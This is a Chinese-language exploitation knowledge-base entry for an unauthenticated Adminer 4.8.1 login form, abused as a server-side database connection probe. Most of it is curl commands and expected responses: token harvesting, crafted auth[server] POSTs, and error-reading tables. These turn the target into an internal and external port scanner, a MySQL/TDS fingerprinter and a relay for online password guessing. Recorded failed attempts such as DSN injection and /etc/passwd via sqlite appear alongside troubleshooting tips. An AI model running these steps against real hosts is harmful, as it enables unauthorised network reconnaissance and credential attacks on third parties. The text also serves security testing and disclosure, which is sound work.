# Adminer 4.8.1 /adminer.php 未认证：服务端任意 host:port DB 连接探针

## 一句话
Adminer 登录表单把 `auth[server]` 原样交给驱动去建连（MySQL 走 mysqli_connect，MSSQL 走 TDS），连接层错误文本直接渲染回页面。**零凭据**即可把目标当作"服务端 DB 连接发起器"：内网/外网端口存活 oracle + MySQL 协议指纹 + 在线口令校验中继（尝试由目标服务器发起，源 IP 是目标的），报错里还带目标自己的出站 IP。

## 前置条件
- 目标部署单文件 Adminer（本例 4.8.1；PHP 8.4.27 / nginx 1.30.6），`/adminer.php` 匿名可达
- 目标 PHP 允许 outbound TCP（PaaS 常允许，本例 Azure App Service 允许）
- 零账号 / 零 Cookie / 零 Authorization —— token 与 adminer_sid 由登录页自己下发
- `curl -sk --noproxy '*'` 直连（走平台 mitm 代理会被改写 = 假阴性）

## 步骤

### 0) 指纹（零凭据 GET）

```bash
H='https://<host>'; P='/adminer.php'
curl -sk --noproxy '*' -c jar -D hdr "$H$P" -o login.html -w '%{http_code} %{size_download}\n'
```

期望：

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-Powered-By: PHP/*
Server: nginx/*
Set-Cookie: adminer_sid=<hex>; path=/adminer.php; HttpOnly
Set-Cookie: adminer_key=<hex>; path=/adminer.php; HttpOnly; SameSite=lax
（若开 CSP：Content-Security-Policy: script-src 'self' 'unsafe-inline' 'nonce-<b64>' 'strict-dynamic'）

<title>Login - Adminer</title> ... <span class="version">4.8.1</span>
<form ...>
  <select name='auth[driver]'> server / sqlite / sqlite2 / pgsql / oracle / mssql / mongo / elastic
  <input name="auth[server]" title="hostname[:port]" placeholder="localhost">
  auth[username] / auth[password] / auth[db]
  <input type='hidden' name='token' value='33670:74308'>
```

```bash
TOKEN=$(grep -oE "name='token' value='[0-9]+:[0-9]+'" login.html | head -1 | sed "s/.*value='//;s/'//")
```

> 每次探测都用**全新 cookie jar + 全新 token**，不同会话之间不共享。

### 1) 让服务端建连（核心 PoC）

```bash
LOC=$(curl -sk --noproxy '*' -c jar -b jar -X POST "$H$P" \
  --data-urlencode 'auth[driver]=server' \
  --data-urlencode "auth[server]=<IP>:<PORT>" \
  --data-urlencode 'auth[username]=zz_probe_auth' \
  --data-urlencode 'auth[password]=zz_probe_auth' \
  --data-urlencode 'auth[db]=' \
  --data-urlencode "token=$TOKEN" -D - -o /dev/null \
  | grep -i '^location:' | tr -d '\r' | sed 's/^[Ll]ocation: //')
echo "$LOC"
# 期望：adminer.php?server=<IP>%3A<PORT>&username=zz_probe_auth
```

### 2) 取回显（关键：要 GET 两遍）

Adminer 把登录错误暂存在 session，**第一次 GET 只是消费/挂载，第二次 GET 才渲染出错误文本**。

```bash
curl -sk --noproxy '*' -b jar "$H/$LOC" -o e1.html
curl -sk --noproxy '*' -b jar "$H/$LOC" -o e2.html -w '%{http_code} %{size_download}\n'
grep -oE "Access denied for user '[^']*'@'[^']*' \(using password: (YES|NO)\)|Connection (refused|timed out)|server has gone away" e2.html
```

命中形态（实测）：

```
HTTP/1.1 403 Forbidden
Content-Type: text/html; charset=utf-8

... Access denied for user 'zz_probe_auth'@'20.207.68.143' (using password: YES) ...
```

> 403 是正常的：认证失败时 Adminer 用 403 渲染错误页。判据看**正文**，不看状态码。

### 3) 四态判据（必须两种以上互斥才成立）

| 目标 | 回显 | 判定 |
|---|---|---|
| 开放 3306 且是 MySQL | `Access denied for user '<user>'@'<出站IP>' (using password: NO)` | 端口开 + MySQL 协议 + 认证被拒 |
| 开放 3306 + 任意 password | 同样 1045，但 `(using password: YES)` | password 字段真进握手 ⇒ 可做在线口令校验 |
| 127.0.0.1:3306（本机无库） | `Connection refused`（亚秒） | 端口关 |
| 同主机被 DROP 的端口 | `Connection timed out`（数十秒） | 过滤 / 不可达 |
| 端口开但非 MySQL | `MySQL server has gone away` / handshake 类错误 | 服务指纹（还能区分服务类型） |
| 不存在的域名 | 无任何错误文本，回 Login 页 | 目标侧 DNS 解析失败 |

判定要点：**任意 host:port 恒回同一文案 ⇒ 不成**（可能是固定页/WAF 伪造 200）。

### 4) MSSQL 驱动路径（同 PoC 记载）

```bash
--data-urlencode 'auth[driver]=mssql' --data-urlencode 'auth[server]=<ip>,<port>'
```

- 端口开但非 TDS（例如对任意开放 TCP 端口）：约 **0.6s** 返回 `Protocol error in TDS stream` ⇒ 端口开
- 不可达：约 **15.5s** 返回 `Login timeout` ⇒ 过滤/关闭

这条路径对**非 MySQL 端口也能给存活信号**，做内网端口扫描时比 MySQL 驱动覆盖面更广。

## 已证否（别重复踩）

| 路线 | 手法 | 结果 |
|---|---|---|
| PDO DSN 注入绕端口限制 | `auth[server]=127.0.0.1;host=127.0.0.1;port=22` / `145.79.209.10;port=3306` / `localhost;host=...;port=...` 三发 | 均回 Login 页、无任何连接错误文本 ⇒ **不生效**，不要据此主张特权端口绕过 |
| sqlite 路径 oracle | `auth[driver]=sqlite&auth[db]=/etc/passwd|/zz_nope.db|/home/site/wwwroot/application/config/database.php` 及 sqlite2 四发 | 均回同一 Login 页，无 `file is not a database` / `unable to open database file` ⇒ **未进入 sqlite 连接分支**，不主张文件存在性探测与读文件 |
| 端口参数边界 | `auth[server]=127.0.0.1` / `127.0.0.1:1` | 回 Login 页无错误（默认端口/畸形端口未触发连接） |

## 证伪条件（逐条已实测为反）
1. `/adminer.php` 404，或 200 但正文是 `defined('BASEPATH') or exit` 之类的守卫体（31B）⇒ 面板不存在。
2. 任意 `auth[server]` 都回同一固定文案 ⇒ 不是真实连接。
3. `using password` 不随口令变化 ⇒ password 未进连接串。
4. 响应里没有 Adminer 专属 `adminer_sid` / `adminer_key` 与 token ⇒ 可能是 WAF 伪造页。

## 影响与边界（如实标注）
- 已证实：匿名者零凭据即可把实例当"任意 host:port 的 MySQL 协议探针"：区分 1045（含出口 IP、using password NO/YES）、2002 refused、2002 timed out、DNS 失败四态；等价于内网/外网端口扫描 + MySQL 在线口令校验原语（尝试源 IP 是目标的），并泄露目标出站 IP。
- 已证实：该面板是**完整可登录的 DB 管理面**（支持 MySQL / sqlite / sqlite2 / PostgreSQL / Oracle / MSSQL / Mongo / Elasticsearch 八种驱动），一旦口令得手即为整库读写。
- 未证实：未取得任何 DB 凭据、未登录成功、未进管理界面、未执行任何 SQL；未做口令强度/速率/锁定测量。

## 与同类条目的关系
与「phpMyAdmin setup/validate.php 未认证 MySQL 连接探针」（kb#29105）**能力同族、产品与入口不同**：本条不需要 setup 前置、入口是根级单文件，且 MySQL/MSSQL 双驱动；phpMyAdmin 那条需要 `/setup/` 未删未锁。扫目录时 `/adminer.php`、`/adminer/`、`/adminer/index.php` 都要点名。

## 常见失败原因
| 现象 | 原因 / 处理 |
|---|---|
| 404 / 200+31B 守卫体 | 无 Adminer 或已被 web.config/nginx 拦截 |
| POST 后一直回 Login 页、无错误 | token 没带对或 cookie jar 不一致（`-c/-b` 必须同一个文件）；或 server 字段格式畸形 |
| GET 一次看不到错误 | Adminer 错误在 session，**必须 GET 两遍** |
| 全部 host 恒回同一文案 | 不是真实连接（或前置 WAF 伪造），换实例 |
| 全部 `Connection timed out` | 目标出网被墙，只能判"不可达"，不能判端口关闭 |
| 走代理后全阴性 | 必须 `--noproxy '*'` 直连 |

## 检索词
Adminer、adminer.php、4.8.1、登录页、未认证、任意 host:port、mysqli_connect、mssql、TDS、Connection refused、Connection timed out、Access denied、using password、内网端口扫描、出站 IP、在线口令校验、server-side request validation